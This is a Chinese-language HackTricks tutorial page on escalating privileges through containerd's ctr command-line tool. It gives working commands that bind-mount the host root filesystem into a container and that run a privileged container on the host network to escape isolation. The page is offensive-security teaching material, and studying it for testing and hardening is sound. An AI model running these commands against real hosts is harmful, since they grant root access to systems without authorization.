# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd（ctr）权限提升

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>基本信息

前往以下链接，了解 **`containerd` 和 `ctr` 在容器技术栈中的位置**：

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## <span class="translation-source-anchor" id="pe-1"></span>权限提升 1

如果发现主机上有 `ctr` 命令（containerd 自带的原生 CLI）：<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

可以列出 containerd 已知的镜像：<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

然后**运行其中一个镜像，并将主机根目录递归绑定挂载到容器根目录**：<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## <span class="translation-source-anchor" id="pe-2"></span>权限提升 2

以特权模式运行容器，并测试能否逃逸。\
可以通过以下方式使用主机网络运行特权容器：<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged` 会授予进程调用者的有效 Linux 功能集，并移除若干隔离控制措施，但能否逃逸取决于具体环境；请使用下一页提到的技术进行测试：<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [containerd 入门](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [ctr image 命令实现](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [ctr run 命令实现](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Linux 内核共享子树文档](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [containerd OCI 软件包：`WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [containerd `ctr` 命令标志](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
